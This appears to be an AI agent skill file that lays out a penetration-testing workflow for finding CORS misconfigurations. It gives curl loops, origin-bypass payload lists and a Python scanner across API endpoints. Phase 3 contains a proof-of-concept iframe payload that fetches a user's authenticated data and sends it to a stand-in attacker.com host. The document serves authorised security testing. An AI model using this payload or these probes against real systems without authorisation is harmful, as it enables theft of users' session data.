---
name: cors-configuration-enumeration
description: >
  Systematically test CORS configurations across endpoints for misconfigurations including
  origin reflection, null origin, subdomain wildcard, and credential exposure issues.
  Use when enumerating CORS configurations or testing for CORS misconfigurations.
---

# CORS Configuration Enumeration

## Purpose

Systematically discover and analyze Cross-Origin Resource Sharing (CORS) configurations
across all endpoints of a web application to identify misconfigurations that could allow
unauthorized cross-origin data access. CORS misconfigurations are among the most common
web security issues and can enable attackers to read sensitive data from authenticated
sessions via malicious websites. Enumeration covers origin reflection testing, null origin
handling, subdomain wildcard patterns, credential scoping, and preflight request analysis.

## Prerequisites

- Target web application URL with authenticated and unauthenticated endpoints identified
- Valid authentication tokens/cookies for testing credential-inclusive scenarios
- CLI tools: curl for manual testing, Python3 for automated scanning
- Proxy configured (Burp Suite) for intercepting and modifying Origin headers
- List of endpoints to test (from prior enumeration phases)
- Understanding of CORS headers and their security implications

## Core Workflow

### Phase 1: Baseline CORS Header Detection

1. Send requests with no Origin header to establish baseline:
   ```
   curl -s -I https://target.com/api/v1/user -H "Cookie: session=<value>"
   ```
2. Send request with the target's own origin:
   ```
   curl -s -I https://target.com/api/v1/user \
     -H "Origin: https://target.com" \
     -H "Cookie: session=<value>" | grep -i "access-control"
   ```
3. Document baseline CORS headers:
   ```
   # Key headers to check:
   # Access-Control-Allow-Origin
   # Access-Control-Allow-Credentials
   # Access-Control-Allow-Methods
   # Access-Control-Allow-Headers
   # Access-Control-Expose-Headers
   # Access-Control-Max-Age
   ```
4. Test multiple endpoints to see if CORS policy varies:
   ```
   for endpoint in /api/v1/user /api/v1/data /api/v1/settings \
     /api/v1/account /api/v1/profile /api/v1/transactions; do
     echo "=== $endpoint ==="
     curl -s -I "https://target.com${endpoint}" \
       -H "Origin: https://evil.com" \
       -H "Cookie: session=<value>" | grep -i "access-control"
     echo ""
   done
   ```

### Phase 2: Origin Reflection Testing

1. Test if the server reflects arbitrary origins:
   ```
   curl -s -I https://target.com/api/v1/user \
     -H "Origin: https://evil.com" \
     -H "Cookie: session=<value>" | grep -i "access-control"

   # Dangerous if response contains:
   # Access-Control-Allow-Origin: https://evil.com
   # Access-Control-Allow-Credentials: true
   ```
2. Test with multiple attacker-controlled origins:
   ```
   for origin in "https://evil.com" "https://attacker.io" \
     "https://malicious-site.net" "http://evil.com"; do
     echo "Origin: $origin"
     curl -s -I https://target.com/api/v1/user \
       -H "Origin: $origin" \
       -H "Cookie: session=<value>" | grep -i "access-control-allow-origin"
     echo ""
   done
   ```
3. Determine if reflection is unconditional (reflects any origin) or conditional (whitelist-based).

### Phase 3: Null Origin Testing

1. Test with null origin header:
   ```
   curl -s -I https://target.com/api/v1/user \
     -H "Origin: null" \
     -H "Cookie: session=<value>" | grep -i "access-control"

   # Dangerous if response contains:
   # Access-Control-Allow-Origin: null
   # Access-Control-Allow-Credentials: true
   ```
2. Null origin can be triggered from:
   - Sandboxed iframes: `<iframe sandbox="allow-scripts" src="...">`
   - Data URIs and file:// protocol
   - Cross-origin redirects in certain browsers
   - Serialized data (data: URLs)
3. Verify exploitability with a sandboxed iframe:
   ```html
   <!-- Proof of concept for null origin exploitation -->
   <iframe sandbox="allow-scripts allow-forms"
     srcdoc="<script>
       fetch('https://target.com/api/v1/user', {credentials:'include'})
         .then(r => r.json())
         .then(d => document.location='https://attacker.com/log?data='+btoa(JSON.stringify(d)));
     </script>">
   </iframe>
   ```

### Phase 4: Subdomain and Domain Pattern Testing

1. Test subdomain variations:
   ```
   for origin in "https://sub.target.com" "https://evil.target.com" \
     "https://test.target.com" "https://staging.target.com" \
     "https://internal.target.com" "https://dev.target.com"; do
     echo "Origin: $origin"
     curl -s -I https://target.com/api/v1/user \
       -H "Origin: $origin" \
       -H "Cookie: session=<value>" | grep -i "access-control-allow-origin"
     echo ""
   done
   ```
2. Test for prefix/suffix matching weaknesses:
   ```
   for origin in "https://target.com.evil.com" \
     "https://eviltarget.com" \
     "https://target.com.attacker.io" \
     "https://attackertarget.com" \
     "https://target.com-evil.com" \
     "https://not-target.com" \
     "https://target.com:evil.com" \
     "https://target.comevil.com"; do
     echo "Origin: $origin"
     curl -s -I https://target.com/api/v1/user \
       -H "Origin: $origin" \
       -H "Cookie: session=<value>" | grep -i "access-control-allow-origin"
     echo ""
   done
   ```
3. Test for regex bypass in origin validation:
   ```
   for origin in "https://target.com%60evil.com" \
     "https://target.com%0d%0aevil.com" \
     "https://target.com%09evil.com" \
     "https://target.com.evil.com" \
     "https://target.com@evil.com" \
     "https://target.com#evil.com" \
     "https://target.com\\evil.com"; do
     echo "Origin: $origin"
     curl -s -I https://target.com/api/v1/user \
       -H "Origin: $origin" \
       -H "Cookie: session=<value>" | grep -i "access-control-allow-origin"
     echo ""
   done
   ```

### Phase 5: Wildcard and Credentials Analysis

1. Test for wildcard origin:
   ```
   curl -s -I https://target.com/api/v1/public \
     -H "Origin: https://anything.com" | grep -i "access-control"

   # Access-Control-Allow-Origin: * is safe ONLY if
   # Access-Control-Allow-Credentials is NOT true
   # Browsers prevent credentialed requests with wildcard origin
   ```
2. Check if Access-Control-Allow-Credentials is set to true:
   ```
   curl -s -I https://target.com/api/v1/user \
     -H "Origin: https://evil.com" \
     -H "Cookie: session=<value>" | \
     grep -i "access-control-allow-credentials"
   ```
3. The critical vulnerability combination:
   ```
   # VULNERABLE: Origin is reflected AND credentials are allowed
   # Access-Control-Allow-Origin: https://evil.com
   # Access-Control-Allow-Credentials: true

   # SAFE: Wildcard without credentials
   # Access-Control-Allow-Origin: *
   # (No Access-Control-Allow-Credentials header)

   # PARTIALLY SAFE: Origin reflected but no credentials
   # Access-Control-Allow-Origin: https://evil.com
   # (No Access-Control-Allow-Credentials: true)
   # -- Still leaks non-authenticated data
   ```

### Phase 6: Preflight Request Analysis

1. Send an OPTIONS preflight request:
   ```
   curl -s -X OPTIONS https://target.com/api/v1/user \
     -H "Origin: https://evil.com" \
     -H "Access-Control-Request-Method: PUT" \
     -H "Access-Control-Request-Headers: Authorization, Content-Type, X-Custom" \
     -i | grep -i "access-control"
   ```
2. Test which methods are allowed cross-origin:
   ```
   for method in GET POST PUT DELETE PATCH OPTIONS HEAD; do
     echo "=== Method: $method ==="
     curl -s -X OPTIONS https://target.com/api/v1/user \
       -H "Origin: https://evil.com" \
       -H "Access-Control-Request-Method: $method" \
       -i | grep -i "access-control-allow-methods"
     echo ""
   done
   ```
3. Test which custom headers are allowed:
   ```
   for header in Authorization X-API-Key X-Custom-Header X-CSRF-Token \
     X-Requested-With Content-Type Accept; do
     echo "=== Header: $header ==="
     curl -s -X OPTIONS https://target.com/api/v1/user \
       -H "Origin: https://evil.com" \
       -H "Access-Control-Request-Method: POST" \
       -H "Access-Control-Request-Headers: $header" \
       -i | grep -i "access-control-allow-headers"
     echo ""
   done
   ```
4. Check Access-Control-Max-Age (preflight cache duration):
   ```
   curl -s -X OPTIONS https://target.com/api/v1/user \
     -H "Origin: https://evil.com" \
     -H "Access-Control-Request-Method: POST" \
     -i | grep -i "access-control-max-age"
   # Very long max-age means preflight is cached; changes take time to propagate
   ```

### Phase 7: Automated Scanning Across All Endpoints

1. Create a comprehensive CORS testing script:
   ```python
   import requests
   import sys

   endpoints = [
       "/api/v1/user",
       "/api/v1/account",
       "/api/v1/settings",
       "/api/v1/transactions",
       "/api/v1/admin",
   ]

   origins = [
       "https://evil.com",
       "null",
       "https://sub.target.com",
       "https://target.com.evil.com",
       "https://eviltarget.com",
       "https://target.com%60evil.com",
   ]

   base_url = "https://target.com"
   cookies = {"session": "<value>"}

   for endpoint in endpoints:
       for origin in origins:
           headers = {"Origin": origin}
           try:
               resp = requests.get(
                   base_url + endpoint,
                   headers=headers,
                   cookies=cookies,
                   verify=False,
                   timeout=10
               )
               acao = resp.headers.get("Access-Control-Allow-Origin", "")
               acac = resp.headers.get("Access-Control-Allow-Credentials", "")

               if acao and acao != base_url:
                   vuln = "CRITICAL" if acac.lower() == "true" else "INFO"
                   print(f"[{vuln}] {endpoint}")
                   print(f"  Origin: {origin}")
                   print(f"  ACAO: {acao}")
                   print(f"  ACAC: {acac}")
                   print()
           except requests.exceptions.RequestException as e:
               print(f"[ERROR] {endpoint} with {origin}: {e}")
   ```
2. Run the script and review results:
   ```
   python3 cors-scan.py > cors-results.txt
   ```
3. Use Burp Suite for passive CORS scanning:
   - Browse all application endpoints through Burp proxy
   - Burp Scanner will flag CORS misconfigurations automatically
   - Review findings in Target > Issues

### Phase 8: Protocol Downgrade and Variation Testing

1. Test HTTP vs HTTPS origin handling:
   ```
   # If the site is HTTPS, test with HTTP origin
   curl -s -I https://target.com/api/v1/user \
     -H "Origin: http://target.com" \
     -H "Cookie: session=<value>" | grep -i "access-control"

   # Accepting HTTP origin on an HTTPS site is a misconfiguration
   ```
2. Test with different ports:
   ```
   curl -s -I https://target.com/api/v1/user \
     -H "Origin: https://target.com:8080" | grep -i "access-control"
   ```
3. Test for Vary: Origin header:
   ```
   # If CORS responses are cached, the server MUST include Vary: Origin
   # Missing Vary header can lead to cache poisoning
   curl -s -I https://target.com/api/v1/data \
     -H "Origin: https://evil.com" | grep -i "vary"
   ```
4. Test Access-Control-Expose-Headers for sensitive header leakage:
   ```
   curl -s -I https://target.com/api/v1/user \
     -H "Origin: https://evil.com" | grep -i "access-control-expose-headers"
   # Check if Authorization, X-API-Key, or other sensitive headers are exposed
   ```

## Quick Reference

| Misconfiguration                | Test Origin                    | Vulnerable Response                        |
|---------------------------------|--------------------------------|--------------------------------------------|
| Origin reflection               | `https://evil.com`             | ACAO reflects evil.com + ACAC: true        |
| Null origin allowed             | `null`                         | ACAO: null + ACAC: true                    |
| Subdomain wildcard              | `https://evil.target.com`      | ACAO reflects + ACAC: true                 |
| Prefix match bypass             | `https://target.com.evil.com`  | ACAO reflects attacker domain              |
| Protocol downgrade              | `http://target.com`            | ACAO allows HTTP on HTTPS site             |
| Missing Vary header             | Any non-self origin            | No `Vary: Origin` with dynamic ACAO        |
| Overly permissive methods       | OPTIONS preflight              | ACAM includes PUT, DELETE unnecessarily    |

## Constraints

- CORS misconfigurations are only exploitable if the victim visits an attacker-controlled page
- Access-Control-Allow-Origin: * cannot be combined with credentials by browser enforcement
- Some CORS misconfigurations are informational if no sensitive data is returned
- Test from the browser to confirm exploitability; curl does not enforce CORS
- Preflight caching (Max-Age) means fixes may take time to propagate
- Different browsers may handle edge cases differently; test in Chrome and Firefox
- Some CDNs and reverse proxies add their own CORS headers, masking the origin server config
- Document each endpoint's CORS configuration separately; policies often vary per route
- Rate limit automated scanning to avoid triggering security controls
- Include proof-of-concept HTML in the report to demonstrate exploitability
